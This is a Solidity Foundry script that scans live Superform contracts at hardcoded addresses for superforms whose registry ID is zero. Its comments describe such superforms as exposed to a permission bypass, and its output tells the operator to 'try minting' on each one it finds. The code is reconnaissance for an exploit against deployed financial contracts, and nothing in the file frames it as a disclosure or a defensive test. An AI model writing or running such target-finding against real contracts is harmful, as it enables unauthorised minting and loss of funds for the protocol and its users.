// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function getSuperformCount() external view returns (uint256);
    function superforms(uint256 index) external view returns (uint256);
    function isSuperform(uint256 superformId) external view returns (bool);
    function getSuperform(uint256 superformId) external view returns (address, uint32, uint64);
}

interface IBaseForm {
    function getStateRegistryId() external view returns (uint8);
}

/**
 * @title FindVulnerableSuperforms
 * @notice Find superforms where formRegistryId = 0 (vulnerable to permission bypass)
 * 
 * Key: The check uses formRegistryId, not formBeaconId!
 * If formRegistryId = 0, then 0 != 0 is false, check passes!
 */
contract FindVulnerableSuperforms is Script {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant FACTORY = 0xD85ec15A9F814D6173bF1a89273bFB3964aAdaEC;
    
    function run() external {
        console.log("=== Finding Vulnerable Superforms ===");
        console.log("Looking for superforms with formRegistryId = 0");
        console.log("These should allow minting (0 != 0 is false)");
        
        ISuperformFactory factory = ISuperformFactory(FACTORY);
        
        // Get count
        uint256 count = factory.getSuperformCount();
        console.log("Total superforms:", count);
        
        uint256 vulnerableCount = 0;
        uint256[] memory vulnerableIds = new uint256[](count);
        
        console.log("\n=== Checking Each Superform ===");
        
        // Check first 50 superforms
        uint256 maxCheck = count < 50 ? count : 50;
        
        for (uint256 i = 0; i < maxCheck; i++) {
            uint256 superformId = factory.superforms(i);
            
            // Get superform details
            (address superform, uint32 formImplId, uint64 chainId) = factory.getSuperform(superformId);
            
            // Check formRegistryId (this is what matters!)
            try IBaseForm(superform).getStateRegistryId() returns (uint8 formRegistryId) {
                if (formRegistryId == 0) {
                    vulnerableIds[vulnerableCount] = superformId;
                    vulnerableCount++;
                    
                    console.log("\n*** VULNERABLE SUPERFORM FOUND ***");
                    console.log("Index:", i);
                    console.log("SuperformId:", superformId);
                    console.log("Superform Address:", superform);
                    console.log("Form Implementation ID:", formImplId);
                    console.log("Form Registry ID:", formRegistryId);
                    console.log("Chain ID:", chainId);
                    console.log("*** This should allow minting! ***");
                }
            } catch {
                // Superform might not implement or might revert
                // Skip it
            }
        }
        
        console.log("\n=== Summary ===");
        console.log("Total checked:", maxCheck);
        console.log("Vulnerable superforms found:", vulnerableCount);
        
        if (vulnerableCount > 0) {
            console.log("\n=== Vulnerable Superform IDs ===");
            for (uint256 i = 0; i < vulnerableCount; i++) {
                console.log("Vulnerable ID", i, ":");
                console.log(vulnerableIds[i]);
            }
            console.log("\n*** Try minting for these superforms! ***");
        } else {
            console.log("\nNo vulnerable superforms found (formRegistryId = 0)");
            console.log("All superforms might have non-zero formRegistryId");
        }
    }
}






